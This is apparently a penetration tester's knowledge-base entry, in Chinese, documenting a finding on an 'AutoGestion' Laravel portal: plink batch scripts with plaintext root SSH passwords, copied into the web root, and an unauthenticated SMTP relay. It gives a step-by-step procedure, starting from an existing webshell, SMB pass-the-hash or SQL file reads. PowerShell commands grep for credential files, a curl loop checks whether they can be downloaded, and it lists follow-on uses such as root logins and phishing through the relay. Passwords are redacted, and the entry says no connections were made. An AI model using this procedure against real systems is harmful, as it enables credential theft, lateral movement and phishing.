# AutoGestion 员工自助平台：源码 scripts 目录明文硬编码 3 组 SSH 凭据 + 未认证 SMTP 中继

## 影响面 / 原理
AutoGestion 是 PHP/Laravel 写的员工自助改密/管理门户，部署在 Windows + Apache（实例名如 `Apache24-autogestion`）。
应用把「用 plink 建 SSH 本地端口转发到 MySQL」的运维脚本放在 `application/scripts/` 下；
plink 不支持交互输入口令，运维就把 `-pw` 明文写进 .bat：
- `root@<BACKUP_HOST>.<DOMAIN>:22` / `-pw <REDACTED>`
- `root@<MONITOR_HOST>.<DOMAIN>:22` / `-pw <REDACTED>`（与上一条**同一口令**）
- `operador@<DB_TUNNEL_HOST>:22` / `-pw <REDACTED>`

同一批脚本还被复制到 **Laravel 的 `public/`（web 根）** 下的 `scripts/` 子目录。若该实例目录列举/静态文件服务可达，
这些 .bat/.vbs 可从 HTTP 直接下载，等于把内网 root SSH 口令暴露到互联网侧。
同目录 `enviarMail.vbs` 还配置了未认证 SMTP 中继（`<MAIL_RELAY>:25`，sendusername/sendpassword 被注释）。

## 前置条件
1. 能读到 `<APP_HOST>` 上的文件，任一即可：
   - 已存在的 webshell / 命令马（本例即 8090 端口既有 PHP 命令马，身份仅需域普通用户）
   - SMB `C$` 只读（域管 NT 哈希 PtH / 有效票据 / 明文口令）
   - SQL Server `OPENROWSET(BULK)` 等任意文件读
2. 目录名以实际为准，常见两套：
   - `C:\Apache24-autogestion\autogestion\application\scripts\`
   - `C:\Apache24-sistemasPai\htdocs\autoGestion\public\scripts\`（web 根副本）

## 步骤 1：只读取文件（命令马 / webshell 示例）
```powershell
Get-ChildItem 'C:\Apache24-autogestion\autogestion\application\scripts' | Select-Object Name,Length,LastWriteTime
Get-Content -LiteralPath 'C:\Apache24-autogestion\autogestion\application\scripts\tunelMysqlSrvBackup01.bat'
Select-String -Path 'C:\Apache24-autogestion\autogestion\application\scripts\*.bat' -Pattern 'plink|-pw|ssh'
Select-String -Path 'C:\Apache24-autogestion\autogestion\application\scripts\*.vbs' -Pattern 'smtpserver|sendusername|sendpassword|From'
```
无 PowerShell 时（cmd）：`dir` / `type "C:\...\tunelMysqlSrvBackup01.bat"`。

## 步骤 2：判据
三件事同时出现即成立：
1. .bat 内 `plink.exe -N <user>@<host> -pw <口令> -P 22 -L <本地端口>:127.0.0.1:3306`
   —— 口令是可直接登录的明文，不是占位符、不是环境变量替换；
2. 至少 2 组不同主机（本例 3 组，其中两台 root 且口令相同）；
3. 同批文件（或同名副本）位于 web 根可静态访问目录 `public/scripts/`。

## 步骤 3：HTTP 侧验证（副本是否可下载）
```bash
for p in tunelMysqlSrvBackup01.bat tunelMysqlSrvMonitoreo.bat tunelMysqlIDS.bat enviarMail.vbs; do
  curl -sS -o /dev/null -w "%{http_code} %{size_download} $p\n" "http://<APP_HOST>/scripts/$p"
done
```
`200` + 正文出现 `-pw` ⇒ 互联网侧可直接读取凭据。

## 步骤 4：SMTP 未认证中继
`Get-Content ...\enviarMail.vbs`
判据：`smtpserver` / `smtpserverport` 有值，而 `sendusername` / `sendpassword` 被注释或不填，From 为平台业务地址。
此时 25/tcp 可达即可匿名投递（是否真开放需另行发信测试）。

## 后续利用面（需另行授权）
- 用 3 组 SSH 凭据直连：生产备份机 root、监控机 root、DB 隧道账号（本轮**未发起任何 SSH 连接**）。
- 备份机通常存有全量数据库/文件备份，等同数据面全拿。
- 未认证 SMTP：以平台官方发件地址对外/对内投递邮件（钓鱼、内部社工）。

## 失败时的常见原因
- **路径不存在**：先 `Get-ChildItem C:\` 列根目录；部署目录可能是 `Apache24-autogestion` / `Apache24-sistemasPai` / `AppServ`，脚本内部还引用另一套绝对路径（本例 `C:\AppServ\autogestion\application\scripts\plink.exe`）。
- **命令马身份不足**：`Get-Content` 报 Access denied → `whoami` 确认身份，改用 `C$` 或更高权限上下文。
- **只看了一个文件名**：多数部署会有 `tunelMysql*.bat` 系列，用 `Select-String -Pattern 'plink'` 全目录扫。
- **HTTP 侧 403/404**：目录列举关闭或站点只映射 public 根 → 走主机侧读文件，不要硬绕 WAF。
- **口令含特殊字符**（如 `*`）：放进 shell 命令行要加引号；plink 本身 `-pw` 直接传。复用前只试一次，避免生产 root 账号锁定。

## 证伪条件
若口令是占位符/变量替换，或账号已禁用/改密（登录 denied），则「可直接登录」不成立；
但「明文硬编码且在 web 根暴露」这一事实仍成立。

## 证据要点（脱敏）
- 目标：`<APP_HOST>`（SRVAPLIC03），站点 `<APP_HOST>:8090`
- 读取方式：既有 PHP 命令马（域普通用户）→ PowerShell `Get-Content`
- 原文关键行：
```
call C:\AppServ\autogestion\application\scripts\plink.exe -N root@<BACKUP_HOST>.<DOMAIN> -pw <REDACTED> -P 22 -L 5556:127.0.0.1:3306
... plink.exe -N root@<MONITOR_HOST>.<DOMAIN> -pw <REDACTED> -P 22 -L 5555:127.0.0.1:3306
... plink.exe -N operador@<DB_TUNNEL_HOST> -pw <REDACTED> -P 22 -L 5557:127.0.0.1:3306
```
- `enviarMail.vbs`：`smtpserver = <MAIL_RELAY>` / `smtpserverport = 25` / sendusername|sendpassword 三行注释 / From = `<platform_mailbox>@<DOMAIN>`
- 本轮仅只读文件，未对上述主机发起任何 SSH/SMTP 连接。

## 与同环境其他条目的边界
- KB 683：同产品 `.env` → 高权 AS/400 profile 口令（不同文件、不同凭据族）。
- KB 664：同主机 interfaces 站 `globales.php` → MySQL/SFTP 明文（不同站点、不同应用）。
- 本条：AutoGestion `scripts/*.bat|*.vbs` → 3 组 SSH + SMTP。三者互为补充，不可互相替代。